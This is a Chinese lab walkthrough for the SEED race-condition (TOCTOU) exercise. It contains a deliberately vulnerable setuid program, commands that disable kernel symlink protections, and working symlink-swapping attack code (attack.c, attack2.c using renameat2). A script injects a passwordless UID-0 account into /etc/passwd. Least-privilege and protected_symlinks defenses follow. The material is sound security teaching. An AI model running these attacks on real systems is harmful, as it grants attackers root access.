# SEED 竞态条件漏洞实验 — 逐步操作指南

> **环境**:SEED Ubuntu 20.04 VM(x86),登录用户 `seed`,口令 `dees`。
> **所有命令都在虚拟机内的终端执行**;带 `sudo` 的命令输入的是 seed 的口令。
> 从任务 2 开始需要**两个终端窗口**:
> - **终端 A**:运行攻击程序
> - **终端 B**:循环运行漏洞程序并监控结果
>
> 所有自己写的文件(vulp.c、attack.c、attack2.c、attack_process.sh 等)统一放在 `~/racecond` 目录里。

开始前建议给虚拟机**拍一次快照**(VMware:虚拟机 → 快照 → 拍摄快照)。讲义警告攻击过程中可能意外清空 `/etc/passwd` 导致无法登录,有快照就能整体回滚。

---

## 0 实验前的准备

### 0.1 需要新安装的内容(结论:无需安装)

本实验讲义**没有要求安装任何新软件**。SEED Ubuntu 20.04 VM 已预装 gcc、bash 等全部所需工具,可自行确认:

```bash
gcc --version
```

预期结果:输出 `gcc version 9.x.x (Ubuntu ...)` 之类,说明编译器可用。

所以本实验唯一要做的环境配置就是下面两件事:**备份 /etc/passwd** 和 **关闭系统防护机制**。

### 0.2 建立工作目录 + 备份 /etc/passwd

【终端 A】

```bash
mkdir -p ~/racecond && cd ~/racecond
sudo cp /etc/passwd /etc/passwd.backup
ls -l /etc/passwd.backup
```

预期结果:能看到 `/etc/passwd.backup`,大小与 `/etc/passwd` 相同。

> 若实验中 `/etc/passwd` 真被弄坏:还能用 sudo 时执行 `sudo cp /etc/passwd.backup /etc/passwd` 恢复;完全进不了系统就用快照回滚。

### 0.3 关闭防护机制(对应讲义 3.1)

【终端 A】

```bash
sudo sysctl -w fs.protected_symlinks=0
sudo sysctl -w fs.protected_regular=0
```

预期输出(两行):

```
fs.protected_symlinks = 0
fs.protected_regular = 0
```

再查一次当前值:

```bash
sysctl fs.protected_symlinks fs.protected_regular
```

预期结果:两项都是 `= 0`。

> 说明:这是 Ubuntu 内置的符号链接防护(20.04 还多一项 `protected_regular`,不关掉连正常写入都会被挡),不关闭则任务 2 的攻击会被内核直接拦截。任务 6.2 会把 symlinks 再打开做对照。**这两个设置重启 VM 后会还原,如果中途重启过 VM,回到这步重新执行一遍。**

---

## 1 编译存在漏洞的程序(对应讲义 3.2)

【终端 A】,在 `~/racecond` 下新建 `vulp.c`(`gedit vulp.c` 或 `nano vulp.c`),内容如下:

```c
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char *fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    /* 获取用户输入 */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {                      /* ① 检查 */
        fp = fopen(fn, "a+");                     /* ② 使用 */
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else printf("No permission \n");
}
```

编译并把它转成 root 所有的 setuid 程序:

```bash
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp
ls -l vulp
```

预期结果:`ls -l` 显示 **`-rwsr-xr-x 1 root root ... vulp`**,权限串里的 **s** 就是 setuid 位生效。

> ⚠ **每次重新编译后都要重新执行 `sudo chown root vulp` 和 `sudo chmod 4755 vulp`**——gcc 生成的新文件所有者是 seed,不带 s 位就不是 root 程序了。后面几处重编译都别忘了这步。

【截图】保存 `ls -l vulp` 的结果(报告里要说明 setuid 程序)。

---

## 2 任务 1:验证魔法口令(对应讲义 4)

### 2.1 手动向 /etc/passwd 末尾添加 test 帐户

【终端 A】

```bash
echo 'test:U6aMy0wojraho:0:0:test:/root:/bin/bash' | sudo tee -a /etc/passwd
tail -n 1 /etc/passwd
```

预期结果:`tail` 输出 `test:U6aMy0wojraho:0:0:test:/root:/bin/bash`,说明已加到文件末尾。

### 2.2 验证免密登录和 root 权限

【终端 A】

```bash
su test
```

在 `Password:` 提示处**直接按回车**(该魔法值是空口令的哈希),预期**不输入任何口令就进入 test 的 shell**。然后:

```bash
whoami
id
```

预期结果:

```
test
uid=0(root) gid=0(root) 组=0(root)
```

`uid=0` 即证明 test 帐户拥有 root 权限(root 的权力来自 UID=0 这个字段,不是名字)。

```bash
exit
```

退出回 seed。

【截图】记录"无需口令登录 + id 显示 uid=0"。

**结论**:魔法口令 `U6aMy0wojraho` 有效——这就是后面攻击要写入的目标行。

### 2.3 删除该条目(讲义要求)

【终端 A】

```bash
sudo sed -i '/^test:/d' /etc/passwd
tail -n 3 /etc/passwd
```

预期结果:test 行已消失,最后几行恢复原样。

---

## 3 任务 2.A:模拟慢速机器(对应讲义 5.1)

### 3.1 给 vulp.c 加 sleep(10)

【终端 A】把 `vulp.c` 中的 if 块改成(即在 access 和 fopen 之间插入一行):

```c
    if (!access(fn, W_OK)) {
        sleep(10);                                /* 模拟慢速机器:10 秒时间窗口 */
        fp = fopen(fn, "a+");
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else printf("No permission \n");
```

重新编译并重新设置 setuid(**两步 sudo 都要做**):

```bash
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp
```

### 3.2 先让 /tmp/XYZ 指向 /dev/null

【终端 A】

```bash
ln -sf /dev/null /tmp/XYZ
ls -ld /tmp/XYZ
```

预期结果:

```
lrwxrwxrwx 1 seed seed 9 ... /tmp/XYZ -> /dev/null
```

### 3.3 触发漏洞程序,在 10 秒窗口内换链接

【终端 A】运行(用管道喂输入,避免手敲):

```bash
echo 'test:U6aMy0wojraho:0:0:test:/root:/bin/bash' | ./vulp
```

预期结果:命令执行后**窗口停住约 10 秒**(正在 sleep,access 已通过)。此刻时间窗口已打开。

**趁这 10 秒内**,【终端 B】把链接换到 /etc/passwd:

```bash
ln -sf /etc/passwd /tmp/XYZ
ls -ld /tmp/XYZ
```

预期结果:`/tmp/XYZ -> /etc/passwd`(在窗口期内完成了偷换)。

### 3.4 验证攻击成功

10 秒后 vulp 恢复运行并退出(无输出即正常)。【终端 A】验证:

```bash
tail -n 1 /etc/passwd
su test        # Password: 处直接回车
id             # 应显示 uid=0(root)
exit
```

预期结果:`/etc/passwd` 末尾多了 test 行;`su test` 免密登录;`id` 显示 uid=0。

【截图】记录 tail 结果与 id 输出。

**原因(报告要写)**:`access()` 检查时链接指向 /dev/null(seed 可写,检查通过),`fopen()` 打开时链接已指向 /etc/passwd——检查与使用之间就是 TOCTOU 时间窗口,而 fopen 以 root 有效身份执行,所以能写任何文件。

### 3.5 清理

【终端 A】

```bash
sudo sed -i '/^test:/d' /etc/passwd
rm -f /tmp/XYZ
```

---

## 4 任务 2.B:真正的攻击(对应讲义 5.2)

### 4.0 恢复无 sleep 版本

【终端 A】把 `sleep(10);` 一行删掉,重新编译 + setuid:

```bash
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp
grep sleep vulp.c        # 应无输出,确认已删干净
```

### 4.1 编写攻击程序 attack.c

【终端 A】创建 `attack.c`:

```c
#include <unistd.h>

int main()
{
    while (1) {
        unlink("/tmp/XYZ"); symlink("/dev/null",   "/tmp/XYZ");
        usleep(100);
        unlink("/tmp/XYZ"); symlink("/etc/passwd", "/tmp/XYZ");
        usleep(100);
    }
    return 0;
}
```

编译:

```bash
gcc attack.c -o attack
```

> **为什么要在 /dev/null 和 /etc/passwd 之间不停切换?**
> `access()` 用的是真实 uid(seed)做检查:链接指向 /etc/passwd 时 seed 没有写权限,检查必失败(打印 No permission)。只有链接指向 seed 可写的对象(/dev/null 全局可写)时检查才通过。所以要赌的是:**access 检查瞬间链接是 /dev/null,fopen 打开瞬间链接已换成 /etc/passwd**。单次命中概率很低,靠循环反复尝试。

### 4.2 编写运行 vulp 并监控结果的脚本

【终端 A】创建 `attack_process.sh`(讲义脚本,`echo` 的内容换成我们要写入的目标行):

```bash
#!/bin/bash
CHECK_FILE="ls -l /etc/passwd"

old=$($CHECK_FILE)
new=$($CHECK_FILE)

while [ "$old" == "$new" ]      # 检查 /etc/passwd 是否被修改
do
    echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp   # 运行漏洞程序
    new=$($CHECK_FILE)
done

echo "STOP... The passwd file has been changed"
```

```bash
chmod +x attack_process.sh
```

### 4.3 发动攻击

先清掉可能存在的旧链接(若上次实验留下 root 所有的 /tmp/XYZ,seed 删不掉):

```bash
sudo rm -f /tmp/XYZ
```

**【终端 A】**启动攻击程序(开始高速切换链接):

```bash
./attack
```

**【终端 B】**(同样在 `~/racecond` 目录下)启动监控脚本:

```bash
./attack_process.sh
```

预期结果:

- 期间终端 B 会反复刷出 `No permission`——这是 access 时链接恰好指向 /etc/passwd 的轮次,属正常现象,说明攻击程序在正常工作;
- **通常 5 分钟内**(快则几十秒)终端 B 输出 **`STOP... The passwd file has been changed`**,脚本自动停止。

【截图】记录 STOP 输出。

### 4.4 验证攻击结果

【终端 B】:

```bash
tail -n 1 /etc/passwd       # 应看到 test 行
su test                     # 直接回车,免密登录
id                          # uid=0(root)
exit
```

验证完后再回到**终端 A 按 Ctrl-C** 停止攻击程序。

【截图】tail + id 结果。

### 4.5 常见故障:/tmp/XYZ 的所有者变成了 root

如果 10 分钟还没成功,先停止攻击(两个终端各 Ctrl-C),检查:

```bash
ls -ld /tmp/XYZ
```

若显示所有者是 **root**(普通应属 seed),攻击已经不可能成功:`unlink()` 和 `symlink()` 是两个独立系统调用,中间存在时间窗口,vulp 的 `fopen(fn, "a+")` 恰好落在窗口里时会以 root 身份新建一个 root 所有的 `/tmp/XYZ`;又因为 /tmp 有黏滞位,seed 权限删不掉它,攻击程序从此失效。

处理(讲义允许用 root 帮忙):

```bash
sudo rm -f /tmp/XYZ
./attack            # 终端 A 重新启动
./attack_process.sh # 终端 B 重新启动
```

**根治办法**见下一步——用原子交换,彻底消除攻击程序自身的竞态。

### 4.6 改进攻击:用 renameat2 原子交换(讲义第 6 节)

先清理现场(把上次写入的 test 行删掉、删链接、停旧攻击程序):

```bash
sudo sed -i '/^test:/d' /etc/passwd
sudo rm -f /tmp/XYZ /tmp/ABC
```

【终端 A】创建 `attack2.c`:

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>

int main()
{
    unsigned int flags = RENAME_EXCHANGE;

    /* 两条符号链接只在开始时建立一次 */
    unlink("/tmp/XYZ");  symlink("/dev/null",   "/tmp/XYZ");
    unlink("/tmp/ABC");  symlink("/etc/passwd", "/tmp/ABC");

    /* 循环内只做原子交换:每交换一次,/tmp/XYZ 与 /tmp/ABC 的指向互换 */
    while (1) {
        renameat2(0, "/tmp/XYZ", 0, "/tmp/ABC", flags);
        usleep(100);
    }
    return 0;
}
```

编译并运行:

```bash
gcc attack2.c -o attack2
./attack2
```

**【终端 B】**重新运行监控脚本:

```bash
./attack_process.sh
```

预期结果:攻击成功,终端 B 输出 `STOP... The passwd file has been changed`;**并且不再出现 /tmp/XYZ 变 root 所有而卡死的情况**。

```bash
tail -n 1 /etc/passwd
su test
id
exit
```

验证后终端 A Ctrl-C 停止攻击程序。

【截图】STOP 输出 + tail + id。

> **为什么这次不会再卡死?** `unlink()+symlink()` 两步之间存在时间窗口(攻击程序自己也有竞态);`renameat2(RENAME_EXCHANGE)` 用**一个**原子系统调用完成两条链接指向的互换,目标程序不可能再"钻空子"抢先创建 root 所有的 /tmp/XYZ。这也是本实验最讽刺/有趣的一点:攻击者修复了自己程序中的竞态条件,才成功利用了目标程序的竞态条件。

---

## 5 防护措施一:应用最小权限原则(对应讲义 6.1)

### 5.1 用 seteuid 修复漏洞程序

原理:程序其实不需要 root 特权去写"用户自己有权写"的文件。进入 main 后立刻**暂时放弃 root 权限**(把有效 uid 降为真实 uid),全程以普通用户身份工作;即使符号链接被偷换,以 seed 身份对 /etc/passwd 的 fopen 也必然失败,漏洞不再可利用。

【终端 A】创建 `vulp_fixed.c`:

```c
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char *fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;
    uid_t euid;

    euid = geteuid();      /* 保存有效 uid(root) */
    seteuid(getuid());     /* 暂时放弃 root 权限 */

    /* 获取用户输入 */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {
        fp = fopen(fn, "a+");
        if (fp == NULL) {                 /* 打不开 = 真实用户确实无权写该文件 */
            perror("fopen");
            return 1;
        }
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else printf("No permission \n");
}
```

用修复版**替换** vulp(同名编译,脚本不用改):

```bash
gcc vulp_fixed.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp
```

> 说明:权限降下来之后,`fopen` 自己就会做权限检查,`access()` 已属多余(保留它无害);`fp == NULL` 的检查必须加,否则 fopen 失败后对 NULL 指针 fwrite 会段错误。若某些程序确实还需要 root 特权,标准写法是"用时 `seteuid(euid)` 临时恢复,用完立刻 `seteuid(getuid())` 放回去"——本程序写文件不需要 root,所以全程放弃即可。

### 5.2 再次攻击,观察结果

先确认防护仍是关闭状态、现场干净:

```bash
sysctl fs.protected_symlinks                     # 应为 0
sudo sed -i '/^test:/d' /etc/passwd              # 清掉上次写入的 test 行
sudo rm -f /tmp/XYZ /tmp/ABC
```

**【终端 A】**`./attack2`(还是用原子交换的攻击程序)
**【终端 B】**`./attack_process.sh`

预期结果:**永远等不到 STOP,脚本一直循环**。期间终端 B 可能交替出现三类输出,全部正常:

- (无输出)access 通过且 fopen 也落在 /dev/null 上 → 数据写进了 /dev/null,无害;
- `No permission` → access 瞬间链接指向 /etc/passwd,seed 无写权限;
- `fopen: Permission denied` → access 时是 /dev/null、fopen 时已被换成 /etc/passwd,但此时程序已无 root 特权,内核拒绝打开。

观察 2~3 分钟,确认 `/etc/passwd` 始终没有被修改(`tail -n 1 /etc/passwd` 没有 test 行),然后两个终端各 Ctrl-C 停止。

【截图】脚本持续运行不停止 + passwd 未变的证据。

**结论(报告要写)**:TOCTOU 窗口依然存在,但攻击者**无法再借 root 权限写文件**——检查与使用两个阶段都以真实用户身份执行,即使链接被偷换,写入 /etc/passwd 的尝试也会被权限系统拒绝。攻击失败,修复有效。

### 5.3 恢复有漏洞的版本(供下一节做对照)

```bash
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp
sudo rm -f /tmp/XYZ /tmp/ABC
```

---

## 6 防护措施二:Ubuntu 内置方案(对应讲义 6.2)

### 6.1 重新开启符号链接保护

【终端 A】

```bash
sudo sysctl -w fs.protected_symlinks=1
sysctl fs.protected_symlinks
```

预期结果:`fs.protected_symlinks = 1`。(protected_regular 保持 0,本节只测 symlinks 这一项。)

确认 `/etc/passwd` 里没有 test 行(有则按前面方法删掉),`sudo rm -f /tmp/XYZ /tmp/ABC` 清理链接。

### 6.2 再次攻击,观察结果

**【终端 A】**`./attack2`
**【终端 B】**`./attack_process.sh`

预期结果:**攻击失败,脚本永远不停止**,`/etc/passwd` 不会被修改。期间终端 B 会交替出现:

- `No permission` —— access 瞬间链接指向 /etc/passwd,seed 无权写;
- **`Segmentation fault`(段错误)** —— access 瞬间链接指向 /dev/null(通过),但 fopen 瞬间被内核拒绝(见下方原理),fopen 返回 NULL,原程序没有检查就 `fwrite(..., NULL)`,崩溃。

观察 2~3 分钟后,两个终端各 Ctrl-C 停止。

【截图】脚本不停止 + "No permission / Segmentation fault" 交替出现 + passwd 未变。

### 6.3 解释(报告必答题)

**(1) 此保护方案是如何工作的?**

`fs.protected_symlinks=1` 时,内核对"黏滞位 + 全局可写"目录(如 /tmp)中的符号链接加了一条跟随规则:**只有当「链接所有者 == 跟随进程的文件系统 uid」或「链接所有者 == 目录所有者」时才允许跟随**。

套到本实验:链接由攻击程序(seed 身份)创建 → 所有者是 **seed**;vulp 以 **root** 的有效身份执行 fopen(跟随者 = root);/tmp 的所有者是 root。`seed ≠ root`、`seed ≠ root`,两个条件都不满足 → 内核对 fopen 返回 EACCES,任何一次打开都会失败,攻击必然失败。

而 `access()` 比较特殊:内核把它当作"以**真实 uid**(seed)提出的问题",此时跟随者 seed == 链接所有者 seed,允许跟随——但随后的写权限检查(真实用户 seed 对 /etc/passwd)不通过,所以打印 No permission。也就是说:检查阶段放行但查不到权限,使用阶段直接被内核拦截。

**(2) 此方案有何限制?**

- 只保护**黏滞位 + 全局可写**目录里的符号链接:普通目录、没有黏滞位的目录、符号硬链接都不在保护范围内;
- 若攻击者**自己拥有该目录**(例如漏洞程序往用户家目录下的 root 文件写数据),链接所有者 == 目录所有者,跟随被允许,保护完全失效;
- 它只是堵住了 /tmp 这一典型场景,**没有从根本上消除 TOCTOU 竞态**(检查与使用之间的窗口依然存在);真正的根治是 6.1 的最小权限原则——让程序在关键操作时根本没有特权可用。

---

## 7 收尾与提交

恢复环境:

```bash
sudo rm -f /tmp/XYZ /tmp/ABC
grep '^test:' /etc/passwd        # 应无输出;若有,按 2.3 的 sed 命令删除
sudo sysctl -w fs.protected_symlinks=1    # 恢复系统默认防护
```

提交要求(讲义第 7 节):带截图的详细实验报告,需包含:

1. 任务 1:免密登录 test + `id` 显示 uid=0 的截图;
2. 任务 2.A:10 秒窗口内换链接、tail 出现 test 行的截图;
3. 任务 2.B:两个版本的攻击程序代码(附解释:为何要 /dev/null ↔ /etc/passwd 切换、为何 renameat2 是原子修复)+ STOP 输出 + su test 后 uid=0 的截图;若遇到过 /tmp/XYZ 变 root 所有,把排查过程也写进去;
4. 防护一:修复后的代码 + 攻击失败的观察与解释;
5. 防护二:攻击失败的观察(含 Segmentation fault 现象)+ 两个必答问题的回答;
6. 代码段都要附解释——只贴代码不解释不给学分。
